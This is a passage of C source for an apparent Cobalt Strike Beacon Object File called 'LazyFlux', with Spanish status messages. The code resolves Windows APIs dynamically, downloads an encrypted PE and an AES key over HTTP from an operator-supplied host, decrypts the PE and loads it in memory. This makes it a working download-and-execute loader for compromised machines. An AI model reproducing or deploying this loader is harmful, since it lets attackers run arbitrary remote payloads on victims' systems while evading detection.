    typedef BOOL (WINAPI *pWinHttpSendRequest)(HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD, DWORD_PTR);
    typedef BOOL (WINAPI *pWinHttpReceiveResponse)(HINTERNET, LPVOID);
    typedef BOOL (WINAPI *pWinHttpQueryDataAvailable)(HINTERNET, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpReadData)(HINTERNET, LPVOID, DWORD, LPDWORD);
    typedef BOOL (WINAPI *pWinHttpCloseHandle)(HINTERNET);

    pWinHttpOpen pWinHttpOpen_fn = (pWinHttpOpen)pGetProcAddress(hWinHttp, "WinHttpOpen");
    pWinHttpConnect pWinHttpConnect_fn = (pWinHttpConnect)pGetProcAddress(hWinHttp, "WinHttpConnect");
    pWinHttpOpenRequest pWinHttpOpenRequest_fn = (pWinHttpOpenRequest)pGetProcAddress(hWinHttp, "WinHttpOpenRequest");
    pWinHttpSendRequest pWinHttpSendRequest_fn = (pWinHttpSendRequest)pGetProcAddress(hWinHttp, "WinHttpSendRequest");
    pWinHttpReceiveResponse pWinHttpReceiveResponse_fn = (pWinHttpReceiveResponse)pGetProcAddress(hWinHttp, "WinHttpReceiveResponse");
    pWinHttpQueryDataAvailable pWinHttpQueryDataAvailable_fn = (pWinHttpQueryDataAvailable)pGetProcAddress(hWinHttp, "WinHttpQueryDataAvailable");
    pWinHttpReadData pWinHttpReadData_fn = (pWinHttpReadData)pGetProcAddress(hWinHttp, "WinHttpReadData");
    pWinHttpCloseHandle pWinHttpCloseHandle_fn = (pWinHttpCloseHandle)pGetProcAddress(hWinHttp, "WinHttpCloseHandle");

    if (!pWinHttpOpen_fn || !pWinHttpConnect_fn || !pWinHttpOpenRequest_fn || !pWinHttpSendRequest_fn ||
        !pWinHttpReceiveResponse_fn || !pWinHttpQueryDataAvailable_fn || !pWinHttpReadData_fn || !pWinHttpCloseHandle_fn) return data;

    HINTERNET hSession = pWinHttpOpen_fn(L"LazyFlux-Loader/1.0", 0, NULL, NULL, 0);
    if (!hSession) return data;
    HINTERNET hConnect = pWinHttpConnect_fn(hSession, whost, (WORD)port, 0);
    if (!hConnect) { pWinHttpCloseHandle_fn(hSession); return data; }
    HINTERNET hRequest = pWinHttpOpenRequest_fn(hConnect, L"GET", wresource, NULL, NULL, NULL, 0);
    if (!hRequest) { pWinHttpCloseHandle_fn(hConnect); pWinHttpCloseHandle_fn(hSession); return data; }
    if (!pWinHttpSendRequest_fn(hRequest, NULL, 0, NULL, 0, 0, 0)) goto cleanup;
    if (!pWinHttpReceiveResponse_fn(hRequest, NULL)) goto cleanup;

    DWORD dwSize = 0;
    while (pWinHttpQueryDataAvailable_fn(hRequest, &dwSize) && dwSize > 0) {
        char* tmp = (char*)pVirtualAlloc_fn(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!tmp) break;
        DWORD read = 0;
        if (!pWinHttpReadData_fn(hRequest, tmp, dwSize, &read)) { pVirtualFree_fn(tmp, 0, MEM_RELEASE); break; }
        if (buffer_size + read > buffer_capacity) {
            size_t new_cap = (buffer_size + read) * 2;
            unsigned char* new_buf = (unsigned char*)pVirtualAlloc_fn(NULL, new_cap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (!new_buf) { pVirtualFree_fn(tmp, 0, MEM_RELEASE); break; }
            if (buffer) { my_memcpy(new_buf, buffer, buffer_size); pVirtualFree_fn(buffer, 0, MEM_RELEASE); }
            buffer = new_buf;
            buffer_capacity = new_cap;
        }
        my_memcpy(buffer + buffer_size, tmp, read);
        buffer_size += read;
        pVirtualFree_fn(tmp, 0, MEM_RELEASE);
        dwSize = 0;
    }

    if (buffer_size) {
        data.data = pVirtualAlloc_fn(NULL, buffer_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (data.data) {
            my_memcpy(data.data, buffer, buffer_size);
            data.len = buffer_size;
        }
    }
    if (buffer) pVirtualFree_fn(buffer, 0, MEM_RELEASE);

cleanup:
    pWinHttpCloseHandle_fn(hRequest);
    pWinHttpCloseHandle_fn(hConnect);
    pWinHttpCloseHandle_fn(hSession);

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef BOOL (WINAPI *pFreeLibrary)(HMODULE);
    pFreeLibrary pFreeLibrary_fn = (pFreeLibrary)pGetProcAddress(hKernel32, "FreeLibrary");
    if (pFreeLibrary_fn) pFreeLibrary_fn(hWinHttp);

    return data;
}

// ================================
// PARSER ARGS
// ================================
static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOOL* flux) {
    char buf[256] = {0};
    if (alen >= sizeof(buf)) alen = sizeof(buf) - 1;
    my_memcpy(buf, args, alen);
    buf[alen] = 0;

    int i = 0, h = 0, p = 0, f1 = 0, f2 = 0;
    while (buf[i] && buf[i] != ':' && h < 63) host[h++] = buf[i++];
    host[h] = 0;
    if (buf[i] != ':') return;
    i++;
    while (buf[i] && buf[i] != '/' && p < 63) {
        if (buf[i] < '0' || buf[i] > '9') return;
        *port = *port * 10 + (buf[i++] - '0');
    }
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != '/' && f1 < 63) pe[f1++] = buf[i++];
    pe[f1] = 0;
    if (buf[i] != '/') return;
    i++;
    while (buf[i] && buf[i] != ' ' && f2 < 63) key[f2++] = buf[i++];
    key[f2] = 0;
    if (buf[i] == ' ' && buf[i+1] == '1') *flux = TRUE;
}

// ================================
// GO
// ================================
void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[LazyFlux] Iniciando...\n");

    char host[64] = {0};
    int  port = 0;
    char pe[64] = {0};
    char key[64] = {0};
    BOOL flux = FALSE;

    ParseArgs(args, alen, host, &port, pe, key, &flux);
    g_enableFlux = flux;

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Parsed: %s:%d/%s/%s flux=%d\n", host, port, pe, key, flux);

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef int (WINAPI *pMultiByteToWideChar)(UINT, DWORD, LPCSTR, int, LPWSTR, int);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pMultiByteToWideChar pMultiByteToWideChar_fn = (pMultiByteToWideChar)pGetProcAddress(hKernel32, "MultiByteToWideChar");
    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    wchar_t* whost = NULL;
    wchar_t* wpe = NULL;
    wchar_t* wkey = NULL;
    DATA PE = {0};
    DATA keyData = {0};

    int len = pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    whost = (wchar_t*)pVirtualAlloc_fn(NULL, len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!whost) goto cleanup;
    pMultiByteToWideChar_fn(CP_UTF8, 0, host, -1, whost, len);

    len = pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wpe = (wchar_t*)pVirtualAlloc_fn(NULL, len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wpe) goto cleanup;
    pMultiByteToWideChar_fn(CP_UTF8, 0, pe, -1, wpe, len);

    len = pMultiByteToWideChar_fn(CP_UTF8, 0, key, -1, NULL, 0);
    if (len <= 0) goto cleanup;
    wkey = (wchar_t*)pVirtualAlloc_fn(NULL, len * sizeof(wchar_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!wkey) goto cleanup;
    pMultiByteToWideChar_fn(CP_UTF8, 0, key, -1, wkey, len);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Descargando PE cifrado\n");
    PE = GetData(whost, port, wpe, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!PE.data || PE.len == 0) goto cleanup;

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Descargando clave AES\n");
    keyData = GetData(whost, port, wkey, pVirtualAlloc_fn, pVirtualFree_fn);
    if (!keyData.data || keyData.len == 0) goto cleanup;

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Desencriptando PE\n");
    DecryptAES((char*)PE.data, (DWORD*)&PE.len, (char*)keyData.data, (DWORD)keyData.len);

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Cargando PE\n");
    PELoader((char*)PE.data, (DWORD)PE.len);

    BeaconPrintf(CALLBACK_OUTPUT, "[LazyFlux] Finalizado\n");

cleanup:
    if (whost) pVirtualFree_fn(whost, 0, MEM_RELEASE);
    if (wpe) pVirtualFree_fn(wpe, 0, MEM_RELEASE);
    if (wkey) pVirtualFree_fn(wkey, 0, MEM_RELEASE);
    if (PE.data) pVirtualFree_fn(PE.data, 0, MEM_RELEASE);
    if (keyData.data) pVirtualFree_fn(keyData.data, 0, MEM_RELEASE);
}
